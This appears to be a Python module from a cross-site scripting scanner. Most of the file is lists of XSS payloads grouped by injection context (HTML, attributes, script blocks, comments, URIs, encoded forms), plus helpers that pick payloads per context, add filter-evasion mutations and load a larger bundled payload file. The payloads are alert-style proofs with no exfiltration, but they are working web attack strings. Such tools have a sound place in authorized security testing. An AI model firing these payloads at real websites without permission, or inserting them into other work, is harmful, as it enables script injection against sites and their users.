from __future__ import annotations

import os
import secrets

from . import mutate

BUNDLED_FULL = os.path.join(os.path.dirname(__file__), "data", "payloads_full.txt")

DEFAULT = [
    '"><svg onload=alert(1)>',
    "'><svg onload=alert(1)>",
    '"><svg/onload=alert(1)>',
    '<svg onload=alert(1)>',
    '<svg/onload=alert(1)>',
    '<svg onload=alert()>',
    '"><svg onload=alert()>',
    '"><img src=x onerror=alert(1)>',
    "'><img src=x onerror=alert(1)>",
    '<img src=x onerror=alert(1)>',
    '<img/src=x/onerror=alert(1)>',
    '<img src onerror=alert(1)>',
    '"><img src onerror=alert(1)>',
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    '"><script>alert(document.domain)</script>',
    '<body onload=alert(1)>',
    '"><body onload=alert(1)>',
    '<body/onpageshow=alert(1)>',
    '"><body onpageshow=alert(1)>',
    '"><details open ontoggle=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<details/open/ontoggle=alert(1)>',
    '"><marquee onstart=alert(1)>',
    '<marquee onstart=alert(1)>',
    '"><input autofocus onfocus=alert(1)>',
    '<input autofocus onfocus=alert(1)>',
    '"><select autofocus onfocus=alert(1)>',
    '"><textarea autofocus onfocus=alert(1)>',
    '"><button autofocus onfocus=alert(1)>',
    '"><keygen autofocus onfocus=alert(1)>',
    '"><video src=x onerror=alert(1)>',
    '"><audio src=x onerror=alert(1)>',
    '<audio src=x onerror=alert(1)>',
    '<video/src=x/onerror=alert(1)>',
    '"><video autoplay onplay=alert(1)><source src=x type=video/mp4></video>',
    '<video autoplay onloadstart=alert(1)><source src=x></video>',
    '<track src=x onerror=alert(1)>',
    '"><iframe src=javascript:alert(1)>',
    '<iframe src=javascript:alert(1)>',
    '<iframe srcdoc="<img src=x onerror=alert(1)>">',
    '"><object data=javascript:alert(1)>',
    '<object data=javascript:alert(1)>',
    '"><embed src=javascript:alert(1)>',
    '<embed src=javascript:alert(1)>',
    '<a href=javascript:alert(1)>x</a>',
    '<div onpointerover=alert(1)>x</div>',
    '<div onpointerenter=alert(1) style=display:block;height:9999px>x</div>',
    '<xss id=x tabindex=1 onfocus=alert(1) autofocus></xss>',
    '<form><button formaction=javascript:alert(1)>x</button></form>',
    '<form><button formaction=javascript:alert(1)>x',
    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    '<svg><animate attributeName=x onend=alert(1) dur=1s begin=0s>',
    '<img src=x onerror=alert(String.fromCharCode(88,83,83))>',
    "'-alert(1)-'",
    '";alert(1)//',
    "';alert(1)//",
    'javascript:alert(1)',
    '"\'><svg onload=alert(1)>',
    '<svg><script>alert(1)</script></svg>',
    '"><svg><script>alert(1)</script></svg>',
    '<image src=x onerror=alert(1)>',
    '<input autofocus onfocusin=alert(1)>',
    '"><input autofocus onfocusin=alert(1)>',
    '<svg onload=alert`1`>',
    '"><svg onload=alert`1`>',
    '"><svg onload=top[/al/.source+/ert/.source](1)>',
    '"><svg onload=(alert)(1)>',
    '"><svg onload=confirm(1)>',
    '"><img src=x onerror=prompt(1)>',
    '<img//////src=x onerror=alert(1)//',
    '"><img//////src=x onerror=alert(1)//',
    'javascript:/*--></title></style></textarea></script></xmp><svg/onload=alert(1)>',
    '\'"></title></style></textarea></script></xmp><svg onload=alert(1)>',
    '</noscript></xmp><svg onload=alert(1)>',
    '<svg><set attributeName=x onbegin=alert(1) dur=1s>',
    '<svg><animatetransform onbegin=alert(1) attributeName=transform dur=1s>',
    '<style>@keyframes x{from{left:0}to{left:9px}}</style><xss style="position:absolute;animation-name:x" onanimationstart=alert(1)></xss>',
    '"><style>@keyframes x{from{left:0}to{left:9px}}</style><xss style="position:absolute;animation-name:x" onanimationstart=alert(1)></xss>',
    '<svg><a xlink:href=javascript:alert(1)><text x=10 y=20>x</text></a></svg>',
    '<math><maction actiontype=statusline xlink:href=javascript:alert(1)>x</maction></math>',
]

CONTEXT_PAYLOADS = {
    "html": [
        '"><svg onload=alert(1)>',
        "'><svg onload=alert(1)>",
        '<svg onload=alert(1)//',
        '<img src=x onerror=alert(1)//',
        '"><svg onload=alert(1)//',
        "'><img src=x onerror=alert(1)//",
        '"><svg/onload=alert(1)>',
        '"><svg onload=alert()>',
        '"><img src=x onerror=alert(1)>',
        "'><img src=x onerror=alert(1)>",
        '"><img src onerror=alert(1)>',
        '<svg onload=alert(1)>',
        '<img src=x onerror=alert(1)>',
        '"><details open ontoggle=alert(1)>',
        '"><body onload=alert(1)>',
        '"><body onpageshow=alert(1)>',
        '"><iframe src=javascript:alert(1)>',
        '"><iframe srcdoc="&lt;img src=x onerror=alert(1)&gt;">',
        '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">',
        '<iframe srcdoc=&lt;script&gt;alert(1)&lt;/script&gt;>',
        '"><script>alert(1)</script>',
        '"><script>alert(document.domain)</script>',
        '"\'><svg onload=alert(1)>',
        '"><svg><script>alert(1)</script></svg>',
        '"><input autofocus onfocus=alert(1)>',
        '"><input autofocus onfocusin=alert(1)>',
        '"><select autofocus onfocus=alert(1)>',
        '"><textarea autofocus onfocus=alert(1)>',
        '"><video autoplay onplay=alert(1)><source src=x type=video/mp4></video>',
        '"><audio src=x onerror=alert(1)>',
        '"><marquee onstart=alert(1)>',
        '"><svg onload=alert`1`>',
        '"><svg><animate onbegin=alert(1) attributeName=x dur=1s>',
        '"><xss id=x tabindex=1 autofocus onfocus=alert(1)></xss>',
        '"><style>@keyframes x{from{left:0}to{left:9px}}</style><xss style="position:absolute;animation-name:x" onanimationstart=alert(1)></xss>',
    ],
    "attribute": [
        '"><svg onload=alert(1)>',
        '" onmouseover=alert(1) x="',
        '" onload="alert(1)',
        "' onload='alert(1)",
        '" autofocus onfocus=alert(1) x="',
        '" style=content-visibility:auto oncontentvisibilityautostatechange=alert(1) x="',
        "' style=content-visibility:auto oncontentvisibilityautostatechange=alert(1) x='",
        '" autofocus onfocusin=alert(1) x="',
        '" onpointerover=alert(1) x="',
        '" onpointerenter=alert(1) x="',
        '" onerror=alert(1) x="',
        '" onload=alert(1) x="',
        '" onclick=alert(1) x="',
        '" ontoggle=alert(1) x="',
        "'><svg onload=alert(1)>",
        "' onmouseover=alert(1) x='",
        "' autofocus onfocus=alert(1) x='",
        "' autofocus onfocusin=alert(1) x='",
        "' onerror=alert(1) x='",
        "' onpointerover=alert(1) x='",
        "');alert(1)//",
        '");alert(1)//',
        "'-alert(1)-'",
        '"onmouseover=alert(1)//',
        "'onmouseover=alert(1)//",
    ],
    "attribute_unquoted": [
        ' onmouseover=alert(1) ',
        ' autofocus onfocus=alert(1) ',
        ' autofocus onfocusin=alert(1) ',
        ' onpointerover=alert(1) ',
        ' onpointerenter=alert(1) ',
        ' onclick=alert(1) ',
        ' src=x onerror=alert(1) ',
        ' onfocusin=alert(1) autofocus ',
    ],
    "script": [
        "';alert(1)//",
        '";alert(1)//',
        "\\';alert(1)//",
        '\\";alert(1)//',
        "'-alert(1)-'",
        '"-alert(1)-"',
        "/;alert(1)//",
        "/-alert(1)-/",
        "x/;alert(1)//",
        "'};alert(1);//",
        "'));alert(1)//",
        "');alert(1)//",
        "1;alert(1)//",
        ";alert(1)//",
        "-alert(1)//",
        "${alert(1)}",
        "${alert`1`}",
        "`;alert(1);//",
        "'+alert(1)+'",
        '"+alert(1)+"',
        '*/alert(1)//',
        '*/alert(1)/*',
        "'*/-alert(1)//",
        "\nalert(1)//",
        "\u2028alert(1)//",
        "\ralert(1)//",
        '</script><svg onload=alert(1)>',
        '</script><script>alert(1)</script>',
        '</script><img src=x onerror=alert(1)>',
        '*/</script><svg onload=alert(1)>',
    ],
    "comment": [
        '--><svg onload=alert(1)>',
        '--!><svg onload=alert(1)>',
        '--><img src=x onerror=alert(1)>',
        '--><script>alert(1)</script>',
        '--><iframe src=javascript:alert(1)>',
        '--><details open ontoggle=alert(1)>',
        '--><svg onload=alert()>',
        '--!><img src=x onerror=alert(1)>',
    ],
    "rcdata": [
        '</textarea><svg onload=alert(1)>',
        '</title><svg onload=alert(1)>',
        '</textarea><img src=x onerror=alert(1)>',
        '</script><svg onload=alert(1)>',
        '</script><img src=x onerror=alert(1)>',
        '</noscript><svg onload=alert(1)>',
        '</noscript><img src=x onerror=alert(1)>',
        '</xmp><svg onload=alert(1)>',
        '</xmp><img src=x onerror=alert(1)>',
        '</textarea><script>alert(1)</script>',
        '</textarea><iframe src=javascript:alert(1)>',
        '</textarea><details open ontoggle=alert(1)>',
        '</title><img src=x onerror=alert(1)>',
        '</title><script>alert(1)</script>',
        '</noembed><svg onload=alert(1)>',
        '</noframes><svg onload=alert(1)>',
        '</style><svg onload=alert(1)>',
        '</plaintext></textarea><svg onload=alert(1)>',
    ],
    "style": [
        '</style><svg onload=alert(1)>',
        '</style><script>alert(1)</script>',
        '</style><img src=x onerror=alert(1)>',
        '</style><svg onload=alert()>',
    ],
    "uri": [
        'javascript:alert(1)',
        'data:text/javascript,alert(1)',
        'javascript:alert(document.domain)',
        'jAvAsCrIpt:alert(1)',
        'java\tscript:alert(1)',
        'java\nscript:alert(1)',
        'javascript:alert`1`',
        '&#106;avascript:alert(1)',
        '&#x6a;avascript:alert(1)',
        'java&#9;script:alert(1)',
        'javascript&#58;alert(1)',
        'javascript&colon;alert(1)',
        '&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)',
        '\x01javascript:alert(1)',
        'data:text/html,<svg onload=alert(1)>',
        '"><svg onload=alert(1)>',
        "'><svg onload=alert(1)>",
    ],
    "encoded": [
        '%3Csvg%20onload%3Dalert(1)%3E',
        '%3Csvg%2Fonload%3Dalert(1)%3E',
        '%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E',
        '%253Csvg%2520onload%253Dalert(1)%253E',
        '%3C/script%3E%3Csvg%20onload%3Dalert(1)%3E',
        '%3Cimg%20src%20onerror%3Dalert(1)%3E',
        '%3Cdetails%20open%20ontoggle%3Dalert(1)%3E',
        '%3Csvg%20onload%3Dalert()%3E',
        '&lt;svg onload=alert(1)&gt;',
        '&lt;img src=x onerror=alert(1)&gt;',
        '&#60;svg onload=alert(1)&#62;',
        '&#x3c;img src=x onerror=alert(1)&#x3e;',
        '&lt;details open ontoggle=alert(1)&gt;',
        '\\u003csvg onload=alert(1)\\u003e',
        '\\x3cimg src=x onerror=alert(1)\\x3e',
        '"><svg onload=alert(1)>',
        '<svg onload=alert(1)>',
    ],
    "event_handler": [
        "'-alert(1)-'",
        "');alert(1)//",
        '"-alert(1)-"',
        '");alert(1)//',
        "\\');alert(1)//",
        "\\'-alert(1)//",
        '\\");alert(1)//',
        '\\"-alert(1)//',
        "&#39;-alert(1)-&#39;",
        "&#39;);alert(1)//",
        "&apos;-alert(1)-&apos;",
        "&#x27;-alert(1)-&#x27;",
        "&quot;-alert(1)-&quot;",
        "&#34;);alert(1)//",
        "1);alert(1)//",
        "-alert(1)-",
        '"><svg onload=alert(1)>',
        "'><svg onload=alert(1)>",
    ],
    "json_reflection": [
        '</script><svg onload=alert(1)>',
        '"><svg onload=alert(1)>',
        '</script><img src=x onerror=alert(1)>',
        '%3Csvg%20onload%3Dalert(1)%3E',
        '%3C/script%3E%3Csvg%20onload%3Dalert(1)%3E',
    ],
}

CONTEXT_PAYLOADS["srcdoc"] = [p for p in CONTEXT_PAYLOADS["html"] if p.startswith("<")]


CONTEXT_PAYLOAD = {
    "html": '"><svg onload=alert(1)>',
    "attribute": '" onmouseover=alert(1) x="',
    "attribute_unquoted": " onmouseover=alert(1) ",
    "uri": "javascript:alert(1)",
    "script": "';alert(1)//",
    "event_handler": "'-alert(1)-'",
    "srcdoc": "<img src=x onerror=alert(1)>",
    "encoded": None,
    "json_reflection": None,
}


def marker():
    return "xq" + secrets.token_hex(4) + "qx"


def marker_shapes(mk):
    digits = "".join(secrets.choice("0123456789") for _ in range(12))
    return ["1" + mk, digits, mk + "@xpars.test", "/" + mk]


def for_context(context, base=None, char_map=None, evade=False):
    out = []
    seen = set()
    for p in CONTEXT_PAYLOADS.get(context, []):
        if p not in seen:
            seen.add(p)
            out.append(p)
    for p in (base if base is not None else DEFAULT):
        if p not in seen:
            seen.add(p)
            out.append(p)
    if evade:
        extra = []
        for p in list(out):
            for v in mutate.variants(p, char_map):
                if v not in seen:
                    seen.add(v)
                    extra.append(v)
        out += extra
    return out


def load(path=None):
    if not path:
        return list(DEFAULT)
    items = []
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            line = line.strip()
            if line:
                items.append(line)
    return items or list(DEFAULT)


def load_full():
    return load(BUNDLED_FULL)
